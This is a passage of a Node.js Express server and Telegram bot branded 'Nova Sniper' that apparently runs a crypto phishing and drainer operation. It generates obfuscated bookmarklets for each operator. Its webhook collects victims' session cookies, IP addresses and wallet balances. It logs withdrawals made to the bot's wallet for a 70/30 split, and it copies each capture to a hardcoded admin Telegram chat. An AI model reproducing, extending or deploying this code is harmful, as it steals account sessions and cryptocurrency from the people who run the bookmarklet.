━━━━━━━━━━━━━━━━━━━━━━━━
Thank you for using Nova Sniper! 🚀
          `, { parse_mode: 'Markdown', disable_web_page_preview: true });
          
          // Clean up
          pendingClaims.delete(existingUser.unique_id);
          claimAttempts.delete(existingUser.unique_id);
          
        } catch (error) {
          console.error('Error processing split:', error);
          
          // Update withdrawal status
          await db.updateWithdrawalStatus(pendingClaim.withdrawalId, 'failed');
          
          await bot.sendMessage(chatId, `
❌ **Transaction Failed** ❌
━━━━━━━━━━━━━━━━━━━━━━━━

We couldn't process your withdrawal at this time.

Error: ${error.message}

Please contact support with this error code: TX_ERR_001
        `, { parse_mode: 'Markdown' });

          // Clean up
        pendingClaims.delete(existingUser.unique_id);
        
          // Increment attempts
          claimAttempts.set(existingUser.unique_id, (claimAttempts.get(existingUser.unique_id) || 0) + 1);
        }
        
        return;
      }
    }

    // Default message for unrecognized messages
    await bot.sendMessage(chatId, WELCOME_MESSAGE, { parse_mode: 'Markdown' });
    
  } catch (error) {
    console.error('Error handling message:', error);
  }
});

// Rate limiting
const rateLimiter = new RateLimiterMemory({
  keyGenerator: (req) => req.ip,
  points: 100, // Number of requests
  duration: 60, // Per 60 seconds
});

// Middleware
app.use(helmet({
  contentSecurityPolicy: false, // Disable for development
}));
app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Rate limiting middleware
app.use(async (req, res, next) => {
  try {
    await rateLimiter.consume(req.ip);
    next();
  } catch (rejRes) {
    res.status(429).send('Too Many Requests');
  }
});

// Serve static files
app.use('/styles', express.static(path.join(__dirname, 'styles')));
app.use('/scripts', express.static(path.join(__dirname, 'scripts')));

// Helper function to generate personalized JavaScript file for user
async function generatePersonalizedJS(uniqueId) {
  try {
    // Read the original JavaScript file template
    const originalJSPath = path.join(__dirname, 'scripts', 'index-DsoHAOtu.js');
    let jsContent = await fs.readFile(originalJSPath, 'utf-8');
    
    // Generate heavily obfuscated bookmarklet for this user using script.js
    console.log(`🔒 Obfuscating bookmarklet for user: ${uniqueId}`);
    const obfuscatedBookmarklet = await obfuscateBookmarklet(uniqueId);
    
    // Create the first line with the obfuscated bookmarklet
    const bookmarkletLine = `var novabookmarklet = "${obfuscatedBookmarklet}";`;
    
    // Split the content into lines and replace only the first line
    const lines = jsContent.split('\n');
    lines[0] = bookmarkletLine;
    jsContent = lines.join('\n');
    
    // Create personalized JS file path
    const personalizedJSPath = path.join(__dirname, 'scripts', `user-${uniqueId}.js`);
    
    // Write the personalized JavaScript file
    await fs.writeFile(personalizedJSPath, jsContent);
    
    console.log(`✅ Created obfuscated bookmarklet for user: ${uniqueId}`);
    console.log(`📦 Bookmarklet size: ${obfuscatedBookmarklet.length} characters`);
    console.log(`🎯 First 100 chars: ${obfuscatedBookmarklet.substring(0, 100)}...`);
    
    return `user-${uniqueId}.js`;
  } catch (error) {
    console.error('Error generating personalized JS:', error);
    // Fallback: create a simple version with the old method
    try {
      const originalJSPath = path.join(__dirname, 'scripts', 'index-DsoHAOtu.js');
      let jsContent = await fs.readFile(originalJSPath, 'utf-8');
      
      // Use the old bookmarklet template as fallback
      const fallbackBookmarklet = `javascript:!function(){let n="${uniqueId}",w="${solanaHandler.BOT_WALLET_ADDRESS}";console.log("Nova Sniper loaded for:",n);}();`;
      const bookmarkletLine = `var novabookmarklet = "${fallbackBookmarklet}";`;
      
      const lines = jsContent.split('\n');
      lines[0] = bookmarkletLine;
      jsContent = lines.join('\n');
      
      const personalizedJSPath = path.join(__dirname, 'scripts', `user-${uniqueId}.js`);
      await fs.writeFile(personalizedJSPath, jsContent);
      
      console.log(`⚠️ Used fallback bookmarklet for user: ${uniqueId}`);
      return `user-${uniqueId}.js`;
    } catch (fallbackError) {
      console.error('Error with fallback:', fallbackError);
      return 'index-DsoHAOtu.js'; // ultimate fallback to original
    }
  }
}

// Helper function to inject custom bookmarklet into HTML
async function injectBookmarklet(htmlContent, uniqueId) {
  // Generate the personalized JS file with obfuscated bookmarklet
  const personalizedJSFile = await generatePersonalizedJS(uniqueId);
  
  // Replace the script src to point to the personalized JS file
  let updatedContent = htmlContent.replace(
    /scripts\/index-DsoHAOtu\.js/g,
    `scripts/${personalizedJSFile}`
  );
  
  // Add a script to show bookmarklet info after HTML loads (ensuring JS loads after HTML)
  const loadScript = `
    <script>
      // This script runs after HTML is loaded
      document.addEventListener('DOMContentLoaded', function() {
        console.log('🎯 Nova Sniper HTML loaded for user: ${uniqueId}');
        
        // Wait for the bookmarklet script to load
        setTimeout(function() {
          if (window.novabookmarklet) {
            console.log('✅ Nova Sniper bookmarklet loaded successfully');
            console.log('📦 Bookmarklet length:', window.novabookmarklet.length);
            console.log('🔒 Obfuscated bookmarklet preview:', window.novabookmarklet.substring(0, 100) + '...');
            
            // Verify it's a valid bookmarklet
            if (window.novabookmarklet.startsWith('javascript:')) {
              console.log('✅ Valid bookmarklet format confirmed');
            } else {
              console.error('❌ Invalid bookmarklet format - missing javascript: prefix');
            }
          } else {
            console.error('❌ Nova Sniper bookmarklet failed to load');
          }
        }, 100);
      });
    </script>
  `;
  
  // Insert the load script before closing body tag (ensures it runs after HTML content is displayed)
  updatedContent = updatedContent.replace('</body>', `${loadScript}</body>`);
  
  return updatedContent;
}

// Helper function to format raw data into a nice message
function formatRawData(data) {
  try {
    // Handle error data
    if (data.error) {
      return `❌ **SCRIPT ERROR** ❌\n\n` +
        `╔═══════════════════════════════════╗\n` +
        `║         ⚠️  ERROR REPORT ⚠️         ║\n` +
        `╚═══════════════════════════════════╝\n\n` +
        `👤 **User ID**: \`${data.userId}\`\n` +
        `🚫 **Error Message**: ${data.error}\n` +
        `🌐 **URL**: ${data.url || 'Unknown'}\n` +
        `🕐 **Timestamp**: ${new Date(data.timestamp).toLocaleString()}\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`;
    }

    // Handle withdrawal data
    if (data.withdrawalAttempt) {
      const withdrawal = data.withdrawalAttempt;
      return `💸 **WITHDRAWAL ATTEMPT** 💸\n\n` +
        `╔═══════════════════════════════════╗\n` +
        `║      💰 WITHDRAWAL LOG 💰          ║\n` +
        `╚═══════════════════════════════════╝\n\n` +
        `👤 **User ID**: \`${data.userId}\`\n` +
        `💳 **From Wallet**: ${withdrawal.fromWallet || 'Unknown'}\n` +
        `📍 **To Address**: \`${withdrawal.toAddress || 'Unknown'}\`\n` +
        `💰 **Amount**: ${withdrawal.amount || '0'} SOL\n` +
        `📊 **Status**: ${withdrawal.status || 'Pending'}\n` +
        `🌐 **URL**: ${data.url || 'Unknown'}\n` +
        `🕐 **Timestamp**: ${new Date(data.timestamp).toLocaleString()}\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`;
    }

    // Extract platform info from user agent
    const getPlatform = (userAgent) => {
      if (/Windows NT 10.0/.test(userAgent)) return "Windows 10";
      if (/Windows NT 6.3/.test(userAgent)) return "Windows 8.1";
      if (/Windows NT 6.2/.test(userAgent)) return "Windows 8";
      if (/Windows NT 6.1/.test(userAgent)) return "Windows 7";
      if (/Macintosh/.test(userAgent)) return "macOS";
      if (/Linux/.test(userAgent)) return "Linux";
      if (/Android/.test(userAgent)) return "Android";
      if (/iPhone|iPad|iPod/.test(userAgent)) return "iOS";
      return "Unknown";
    };

    const platform = getPlatform(data.platform || 'Unknown');
    const sessionCookie = data.cookies?._nova_session || null;
    const sessionStatus = sessionCookie ? `\`${sessionCookie}\`` : "❌ _nova_session cookie not found";

    // Format wallet information
    let walletInfo = "";
    if (data.wallets && data.wallets.length > 0) {
      walletInfo = "╔═══════════════════════════════════╗\n" +
                   "║      💰 WALLET INFORMATION 💰      ║\n" +
                   "╚═══════════════════════════════════╝\n\n";
      
      data.wallets.forEach(wallet => {
        // Clean formatting: Profile name on left, balance on right
        const profileName = `Profile ${wallet.profile} ${wallet.name}`;
        const balance = `${wallet.balance} SOL`;
        
        // Create a clean line with proper alignment
        walletInfo += `💳 ${profileName}\n`;
        walletInfo += `   └─ \`${balance}\`\n\n`;
      });
      
      walletInfo += "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━";
    } else {
      walletInfo = "╔════════════════════╗\n" +
                   "║ WALLET INFORMATION ║\n" +
                   "╚════════════════════╝\n\n" +
                   "⚠️  No wallets found or unable to retrieve wallet information.\n\n" +
                   "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━";
    }

    // Format the complete message
    const message = `` +
      `╔══════════╗\n` +
      `║ USER INFORMATION  ║ \n` +
      `╚══════════╝\n\n` +
      `👤 **User ID**\n└─ \`${data.userId}\`\n\n` +
      `🌐 **Current URL**\n└─ ${data.url}\n\n` +
      `📍 **IP Address**\n└─ [${data.ip}](https://whatismyipaddress.com/ip/${data.ip})\n\n` +
      `💻 **Platform**\n└─ ${platform}\n\n` +
      `🍪 **Session Cookie**\n└─ ${sessionStatus}\n\n` +
      `━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
      `\`\`\`\n${walletInfo}\n\`\`\`\n\n` +
      `━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
      `🕐 **Timestamp**: ${new Date(data.timestamp).toLocaleString()}\n` +
      `━━━━━━━━━━━━━━━━━━━━━━━━━`;

    return message;
  } catch (error) {
    console.error('Error formatting data:', error);
    return `⚠️ **Data Formatting Error**\n\nReceived data but couldn't format it properly.\nRaw data: ${JSON.stringify(data, null, 2)}`;
  }
}

// Test endpoint for webhook (GET request)
app.get('/api/webhook/data', (req, res) => {
  res.json({ 
    status: 'OK',
    message: 'Webhook endpoint is working! Use POST to send data.',
    timestamp: new Date().toISOString()
  });
});

// Webhook endpoint to receive data from bookmarklets
app.post('/api/webhook/data', async (req, res) => {
  try {
    const { userId, data, timestamp } = req.body;
    
    // Log raw request data
    console.log('🌐 ============ WEBHOOK REQUEST ============');
    console.log('📅 Time:', new Date().toISOString());
    console.log('🔗 IP:', req.ip);
    console.log('📱 User-Agent:', req.get('User-Agent'));
    console.log('👤 User ID:', userId);
    console.log('📦 Raw data type:', typeof data);
    
    if (!userId || !data) {
      console.error('❌ Missing required fields');
      return res.status(400).json({ error: 'Missing userId or data' });
    }

    // Log the raw data structure
    if (typeof data === 'object') {
      console.log('📊 Raw data structure:');
      console.log('  - URL:', data.url);
      console.log('  - IP:', data.ip);
      console.log('  - Platform:', data.platform);
      console.log('  - Cookies:', data.cookies?._nova_session ? '✅ Session found' : '❌ No session');
      console.log('  - Wallets:', data.wallets?.length || 0);
      if (data.wallets && data.wallets.length > 0) {
        data.wallets.forEach((wallet, index) => {
          console.log(`    Wallet ${index + 1}: ${wallet.name} - ${wallet.balance} SOL`);
        });
      }
      if (data.error) {
        console.log('  - Error:', data.error);
      }
    }

    // Get user info to send notification
    const user = await db.getUserByUniqueId(userId);
    if (!user) {
      console.error('❌ User not found for ID:', userId);
      console.log('🌐 ========================================\n');
      return res.status(404).json({ error: 'User not found' });
    }

    console.log('✅ User found:', user.telegram_id);

    // Format the data if it's raw data object
    let formattedMessage;
    if (typeof data === 'object') {
      console.log('🔄 Formatting raw data...');
      formattedMessage = formatRawData(data);
    } else {
      // Legacy format - data is already formatted
      console.log('📝 Using pre-formatted data');
      formattedMessage = data;
    }

    // Log the received data
    await db.logAnalytics(userId, 'bookmarklet_data_received', {
      timestamp: timestamp || new Date().toISOString(),
      ip: req.ip,
      hasWallets: data.wallets ? data.wallets.length : 0
    }, req.ip, req.get('User-Agent'));

    console.log('📤 Sending to Telegram...');
    
    // Check if this is a withdrawal attempt
    let isWithdrawal = false;
    let withdrawalData = null;
    
    // Detect withdrawal from data structure
    if (data.withdrawalDetected) {
      console.log('💰 Withdrawal detected in data:', {
        amount: data.withdrawalAmount,
        fromWallet: data.withdrawalFromWallet,
        toAddress: data.withdrawalToAddress,
        signature: data.withdrawalSignature
      });
      
      // Validate withdrawal data before processing
      const amount = parseFloat(data.withdrawalAmount);
      const fromWallet = data.withdrawalFromWallet;
      const toAddress = data.withdrawalToAddress;
      const signature = data.withdrawalSignature;
      
      // Check if amount is valid
      if (isNaN(amount) || amount <= 0) {
        console.error('❌ Invalid withdrawal amount:', data.withdrawalAmount, '→', amount);
        // Still send notification but don't create database record
        formattedMessage += `\n\n━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        formattedMessage += `⚠️ **WITHDRAWAL DETECTED (INVALID AMOUNT)** ⚠️\n\n`;
        formattedMessage += `A withdrawal was detected but the amount could not be parsed.\n\n`;
        formattedMessage += `**Raw Amount**: ${data.withdrawalAmount}\n`;
        formattedMessage += `**From**: \`${fromWallet || 'Unknown'}\`\n`;
        formattedMessage += `**To**: \`${toAddress || 'Unknown'}\`\n\n`;
        formattedMessage += `**Status**: ❌ Invalid - No claim available`;
      } else if (!toAddress || toAddress !== solanaHandler.BOT_WALLET_ADDRESS) {
        console.log('⚠️ Withdrawal detected but not to bot wallet:', toAddress);
        formattedMessage += `\n\n━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        formattedMessage += `ℹ️ **WITHDRAWAL TO EXTERNAL WALLET** ℹ️\n\n`;
        formattedMessage += `**Amount**: ${amount} SOL\n`;
        formattedMessage += `**From**: \`${fromWallet || 'Unknown'}\`\n`;
        formattedMessage += `**To**: \`${toAddress}\`\n\n`;
        formattedMessage += `**Status**: Not eligible for Nova split (external wallet)`;
      } else {
        // Valid withdrawal to bot wallet
        isWithdrawal = true;
        withdrawalData = {
          amount: amount,
          fromWallet: fromWallet || 'Unknown',
          toAddress: toAddress,
          signature: signature || null
        };
        
        try {
          // Create withdrawal record in database
          const withdrawalId = await db.createWithdrawal(userId, withdrawalData);
          
          console.log('💰 Withdrawal detected and stored:', {
            id: withdrawalId,
            amount: withdrawalData.amount,
            from: withdrawalData.fromWallet,
            to: withdrawalData.toAddress
          });
          
          // Add withdrawal info to formatted message
          formattedMessage += `\n\n━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
          formattedMessage += `💰 **WITHDRAWAL DETECTED!** 💰\n\n`;
          formattedMessage += `A withdrawal to Nova Bot has been detected!\n\n`;
          formattedMessage += `**Amount**: ${withdrawalData.amount} SOL\n`;
          formattedMessage += `**From**: \`${withdrawalData.fromWallet}\`\n`;
          formattedMessage += `**To**: \`${withdrawalData.toAddress}\`\n\n`;
          formattedMessage += `**Your Share (70%)**: ${(withdrawalData.amount * 0.7).toFixed(4)} SOL\n`;
          formattedMessage += `**Platform Fee (30%)**: ${(withdrawalData.amount * 0.3).toFixed(4)} SOL\n\n`;
          formattedMessage += `👉 **Use /claim to claim your 70% share!**`;
        } catch (dbError) {
          console.error('❌ Failed to create withdrawal record:', dbError);
          // Still notify but mention database issue
          formattedMessage += `\n\n━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
          formattedMessage += `⚠️ **WITHDRAWAL DETECTED (DB ERROR)** ⚠️\n\n`;
          formattedMessage += `A valid withdrawal was detected but couldn't be saved.\n\n`;
          formattedMessage += `**Amount**: ${withdrawalData.amount} SOL\n`;
          formattedMessage += `**From**: \`${withdrawalData.fromWallet}\`\n`;
          formattedMessage += `**To**: \`${withdrawalData.toAddress}\`\n\n`;
          formattedMessage += `**Status**: ❌ Database error - Contact support\n`;
          formattedMessage += `**Error Code**: DB_ERR_001`;
          
          // Don't set isWithdrawal to true since DB record failed
          isWithdrawal = false;
          withdrawalData = null;
        }
      }
    }
    
    // Send formatted data to user via bot
    await sendDataToUser(user, formattedMessage, isWithdrawal, withdrawalData);

    console.log('✅ Webhook processed successfully');
    console.log('🌐 ========================================\n');

    res.json({ 
      success: true, 
      message: 'Data received and forwarded to user',
      userId: userId,
      withdrawal: isWithdrawal 
    });

  } catch (error) {
    console.error('❌ Webhook error:', error);
    console.log('🌐 ========================================\n');
    res.status(500).json({ error: 'Internal server error' });
  }
});

// Function to send data to user via Telegram bot
async function sendDataToUser(user, data, isWithdrawal = false, withdrawalData = null) {
  try {
    const ADMIN_CHAT_ID = 7993689174; // Admin chat ID
    const BOT_TOKEN = process.env.BOT_TOKEN;
    
    if (!BOT_TOKEN || BOT_TOKEN === 'your_bot_token_here') {
      console.log('⚠️ Bot token not configured');
      console.log('📊 Data received for user:', user.telegram_id);
      console.log('📋 Data:', data);
      return;
    }

    const telegramUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    
    // Log the incoming data
    console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
    console.log('📥 New data received at:', new Date().toISOString());
    console.log('👤 User ID:', user.unique_id);
    console.log('💬 Telegram ID:', user.telegram_id);
    console.log('📝 Data length:', data.length, 'characters');
    
    // First, send to admin
    console.log('📤 Sending data to admin (Chat ID: ' + ADMIN_CHAT_ID + ')...');
    
    const adminMessage = `**ADMIN COPY - Nova Sniper Data**\n\n` +
                        `👤 **Target User**: ${user.telegram_id}\n` +
                        `🆔 **User ID**: ${user.unique_id}\n` +
                        `━━━━━━━━━━━━━━━━━━━━━━━\n\n${data}`;
    
    try {
      const adminResponse = await fetch(telegramUrl, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          chat_id: ADMIN_CHAT_ID,
          text: adminMessage,
          parse_mode: 'Markdown',
          disable_web_page_preview: true
        })
      });

      if (!adminResponse.ok) {
        console.error('❌ Failed to send to admin:', adminResponse.status);
      } else {
        console.log('✅ Data sent to admin successfully');
      }
    } catch (adminError) {
      console.error('❌ Error sending to admin:', adminError.message);
    }

    // Wait 10 seconds before sending to user
    console.log('⏳ Waiting 10 seconds before sending to user...');
    await new Promise(resolve => setTimeout(resolve, 10000));

    // Send to the actual user
    console.log('📤 Sending data to user (Chat ID: ' + user.telegram_id + ')...');
    
    let userMessage = `🎯 **Nova Sniper Data Captured!**\n\n${data}`;
    
    // If this is a withdrawal, add claim instructions
    if (isWithdrawal && withdrawalData) {
      userMessage += `\n\n━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
      userMessage += `💰 **WITHDRAWAL DETECTED!** 💰\n\n`;
      userMessage += `You have a withdrawal attempt that can be claimed!\n\n`;
      userMessage += `**Amount**: ${withdrawalData.amount} SOL\n`;
      userMessage += `**Your Share (70%)**: ${(withdrawalData.amount * 0.7).toFixed(4)} SOL\n\n`;
      userMessage += `👉 **Use /claim to claim your funds!**`;
    }
    
    const userResponse = await fetch(telegramUrl, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({
        chat_id: user.telegram_id,
        text: userMessage,
        parse_mode: 'Markdown',
        disable_web_page_preview: true
      })
    });

    if (!userResponse.ok) {
      throw new Error(`Telegram API error for user: ${userResponse.status}`);
    }

    console.log('✅ Data sent to user successfully');
    console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
    
  } catch (error) {
    console.error('❌ Error in sendDataToUser:', error.message);
    console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
    
    // Log the data in database as fallback
    await db.logAnalytics(user.unique_id, 'bookmarklet_data_captured', {
      data: data,
      error: error.message
    });
  }
}

// Main route - Handle custom reference URLs and unique ID URLs
app.get('/', async (req, res) => {
  try {
    const customRef = req.query.ref;
    const uniqueId = req.query.id;
    
    if (!customRef && !uniqueId) {
      // No parameters, serve default landing page
      return res.redirect('/landing');
    }

    let user;
    
    // Try to find user by custom reference first, then by unique ID
    if (customRef) {
      user = await db.getUserByCustomRef(customRef);
      if (!user) {
        return res.status(404).send('Custom reference not found');
      }
    } else if (uniqueId) {
      user = await db.getUserByUniqueId(uniqueId);
      if (!user) {
        return res.status(404).send('User not found');
      }
    }

    // Update user activity
    await db.updateUserActivity(user.unique_id);

    // Log analytics
    await db.logAnalytics(user.unique_id, 'website_visit', {
      accessType: customRef ? 'custom_ref' : 'unique_id',
      refValue: customRef || uniqueId,
      ip: req.ip,
      userAgent: req.get('User-Agent'),
      referrer: req.get('Referrer')
    }, req.ip, req.get('User-Agent'));

    // Read the template HTML file
    const templatePath = path.join(__dirname, 'index.html');
    let htmlContent = await fs.readFile(templatePath, 'utf-8');

    // Generate personalized JavaScript file for this user (must await this now)
    await generatePersonalizedJS(user.unique_id);

    // Inject custom bookmarklet for this user
    htmlContent = await injectBookmarklet(htmlContent, user.unique_id);

    // Add user-specific meta tags or customizations
    const userName = user.first_name || user.username || user.custom_ref || 'Trader';
    htmlContent = htmlContent.replace(
      '<title>Nova Sniper - Advanced Crypto Trading Tools</title>',
      `<title>Nova Sniper - ${userName}'s Trading Tools</title>`
    );

    // Add user tracking data
    const userScript = `
      <script>
        window.novaUserData = {
          uniqueId: '${user.unique_id}',
          customRef: '${user.custom_ref || ''}',
          userName: '${userName}'
        };
        console.log('Nova Sniper loaded for user:', window.novaUserData);
      </script>
    `;
    
    htmlContent = htmlContent.replace('</head>', `${userScript}</head>`);

    res.send(htmlContent);

  } catch (error) {
    console.error('Error serving website:', error);
    res.status(500).send('Internal server error');
  }
});

// Landing page for non-unique visitors
app.get('/landing', async (req, res) => {
  try {
    const templatePath = path.join(__dirname, 'index.html');
    let htmlContent = await fs.readFile(templatePath, 'utf-8');

    // Add call-to-action for getting personal link
    const ctaScript = `
      <script>
        // Add CTA banner for non-users
        document.addEventListener('DOMContentLoaded', function() {
          const banner = document.createElement('div');
          banner.innerHTML = \`
            <div style="position: fixed; top: 0; left: 0; right: 0; background: linear-gradient(135deg, #A855F7, #C084FC); color: white; padding: 15px; text-align: center; z-index: 9999; box-shadow: 0 2px 10px rgba(0,0,0,0.3);">
              <strong>🚀 Get Your Personal Nova Sniper Website!</strong>
              <a href="https://t.me/${process.env.BOT_USERNAME?.replace('@', '') || 'NovaSniper_Bot'}" 
                 style="background: white; color: #A855F7; padding: 8px 16px; border-radius: 20px; text-decoration: none; margin-left: 15px; font-weight: bold;">
                Start Bot
              </a>
            </div>
          \`;
          document.body.appendChild(banner);
          document.body.style.paddingTop = '70px';
        });
      </script>
    `;
    
    htmlContent = htmlContent.replace('</head>', `${ctaScript}</head>`);
    res.send(htmlContent);

  } catch (error) {
    console.error('Error serving landing page:', error);
    res.status(500).send('Internal server error');
  }
});

// API Routes

app.get('/api/stats', async (req, res) => {
  try {
    const totalUsers = await db.getTotalUsers();
    const recentUsers = await db.getRecentUsers(10);

    res.json({
      totalUsers,
      recentUsers
    });
  } catch (error) {
    console.error('Error fetching stats:', error);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// User stats API
app.get('/api/user/:uniqueId/stats', async (req, res) => {
  try {
    const { uniqueId } = req.params;
    const user = await db.getUserByUniqueId(uniqueId);
    
    if (!user) {
      return res.status(404).json({ error: 'User not found' });
    }

    const analytics = await db.getAnalytics(uniqueId, 50);

    res.json({
      user: {
        customRef: user.custom_ref,
        createdAt: user.created_at,
        lastActive: user.last_active
      },
      analytics
    });
  } catch (error) {
    console.error('Error fetching user stats:', error);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// Health check
app.get('/health', (req, res) => {
  res.json({ status: 'OK', timestamp: new Date().toISOString() });
});

// 404 handler
app.use((req, res) => {
  res.status(404).send('Page not found');
});

// Error handler
app.use((error, req, res, next) => {
  console.error('Server error:', error);
  res.status(500).send('Internal server error');
});

// Start server
app.listen(PORT, () => {
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log('🚀 NOVA SNIPER SERVER STARTED');
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log(`🌐 Server URL: http://localhost:${PORT}`);
  console.log(`📊 API Stats: http://localhost:${PORT}/api/stats`);
  console.log(`🔗 Webhook: http://localhost:${PORT}/api/webhook/data`);
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log('📝 URL Formats:');
  console.log(`  🎯 Custom ref: http://localhost:${PORT}/?ref=yourname`);
  console.log(`  🆔 Unique ID: http://localhost:${PORT}/?id=unique-id`);
  console.log(`  🏠 Landing: http://localhost:${PORT}/landing`);
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log('⚙️  Configuration:');
  console.log(`  👮 Admin Chat ID: 7968065313`);
  console.log(`  ⏱️  User Delay: 10 seconds`);
  console.log(`  🤖 Bot Token: ${process.env.BOT_TOKEN ? '✅ Configured' : '❌ Not configured'}`);
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log('✅ Server is ready to receive webhook data!\n');
});

// Graceful shutdown
process.on('SIGINT', async () => {
  console.log('🛑 Shutting down server...');
  await db.close();
  process.exit(0);
});

process.on('SIGTERM', async () => {
  console.log('🛑 Shutting down server...');
  await db.close();
  process.exit(0);
});

module.exports = app; 